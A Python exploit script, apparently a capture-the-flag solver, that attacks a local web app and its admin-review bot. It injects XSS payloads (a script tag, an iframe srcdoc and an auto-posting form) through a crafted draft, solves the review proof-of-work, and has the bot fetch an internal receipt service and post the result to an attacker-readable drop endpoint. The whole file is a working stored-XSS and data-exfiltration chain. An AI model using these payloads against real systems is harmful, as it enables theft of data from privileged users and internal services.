#!/usr/bin/env python3
from __future__ import annotations

import hashlib
import html
import json
import os
import re
import struct
import time
import urllib.error
import urllib.parse
import urllib.request
from pathlib import Path


ROOT = Path(__file__).resolve().parent
APP = f"http://127.0.0.1:{os.environ.get('APP_PORT', '28080')}"
REVIEW = f"http://127.0.0.1:{os.environ.get('REVIEW_PORT', '28081')}"


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


OPENER = urllib.request.build_opener(NoRedirect)


def req(url: str, data: bytes | None = None, headers: dict[str, str] | None = None):
    request = urllib.request.Request(url, data=data, headers=headers or {})
    try:
        with OPENER.open(request, timeout=15) as res:
            return res.status, dict(res.headers), res.read(1_000_000)
    except urllib.error.HTTPError as exc:
        return exc.code, dict(exc.headers), exc.read(1_000_000)


def create_raw_view(markup: str, label: str) -> str:
    name = b"''''" + struct.pack("<H", 0x1800)
    body = b"&".join([
        b"name=" + urllib.parse.quote_from_bytes(name).encode(),
        b"memo=",
        b"slot=codex08-review-" + urllib.parse.quote(label).encode(),
    ])
    status, headers, _body = req(APP + "/draft.php", body, {"Content-Type": "application/x-www-form-urlencoded"})
    loc = headers.get("Location", "")
    if status != 303 or "id=" not in loc:
        raise RuntimeError(f"draft failed {label}: {status} {loc}")
    return loc + "&" + urllib.parse.urlencode({"carry": markup})


def read_drop(slot: str) -> str:
    status, _headers, body = req(APP + "/drop.php?" + urllib.parse.urlencode({"slot": slot}))
    if status != 200:
        return f"HTTP {status}"
    text = body.decode("utf-8", "replace")
    m = re.search(r"<pre>(.*?)</pre>", text, re.S | re.I)
    return html.unescape(m.group(1)) if m else ""


def get_ticket() -> str:
    status, _headers, body = req(REVIEW + "/")
    if status != 200:
        raise RuntimeError(f"review GET failed {status}")
    text = body.decode("utf-8", "replace")
    m = re.search(r'name="ticket" value="([^"]+)"', text)
    if not m:
        raise RuntimeError("ticket not found")
    return html.unescape(m.group(1))


def solve_stamp(ticket: str, zeros: int = 1) -> str:
    prefix = "0" * zeros
    stamp = 0
    while True:
        s = str(stamp)
        if hashlib.sha256(f"{ticket}:{s}".encode()).hexdigest().startswith(prefix):
            return s
        stamp += 1


def submit_review(internal_url: str) -> dict:
    ticket = get_ticket()
    stamp = solve_stamp(ticket, 1)
    body = urllib.parse.urlencode({"ticket": ticket, "stamp": stamp, "url": internal_url}).encode()
    status, headers, resp = req(REVIEW + "/", body, {"Content-Type": "application/x-www-form-urlencoded"})
    return {"status": status, "headers": headers, "body": resp.decode("utf-8", "replace")[:500], "stamp": stamp}


def js(slot: str) -> str:
    q = urllib.parse.quote(slot)
    return (
        "fetch('http://127.0.0.1:9100/archive/receipt')"
        ".then(r=>r.text())"
        f".then(t=>fetch('/drop.php?slot={q}',{{method:'POST',body:t}}))"
    )


def cases() -> list[tuple[str, str, str]]:
    return [
        ("direct-script", "codex08_reviewer_direct", f"<script>{js('codex08_reviewer_direct')}</script>"),
        ("srcdoc-script", "codex08_reviewer_srcdoc", '<iframe srcdoc="' + html.escape(f"<script>{js('codex08_reviewer_srcdoc')}</script>", quote=True) + '"></iframe>'),
        ("autopost-form", "codex08_reviewer_autopost", '<form method="post" action="/drop.php?slot=codex08_reviewer_autopost"><input name=x value=auto><input type=submit autofocus></form>'),
    ]


def main() -> int:
    results = []
    for label, slot, markup in cases():
        loc = create_raw_view(markup, label)
        internal = "http://127.0.0.1:8080" + loc
        before = read_drop(slot)
        review = submit_review(internal)
        time.sleep(14)
        after = read_drop(slot)
        results.append({"label": label, "slot": slot, "location": loc, "internal_url": internal, "before": before, "review": review, "after": after})
    report = {"app": APP, "review": REVIEW, "results": results, "hits": {r["label"]: r["after"] for r in results if r["after"]}}
    (ROOT / "27_actual_reviewer_launch_probe.json").write_text(json.dumps(report, indent=2, sort_keys=True))
    lines = ["# actual reviewer launch probe", f"app={APP}", f"review={REVIEW}"]
    for r in results:
        lines.append(f"{r['label']}: review_status={r['review']['status']} after={r['after']!r}")
    lines.append("hits=" + json.dumps(report["hits"], sort_keys=True))
    (ROOT / "27_actual_reviewer_launch_probe.out").write_text("\n".join(lines) + "\n")
    print("\n".join(lines))
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
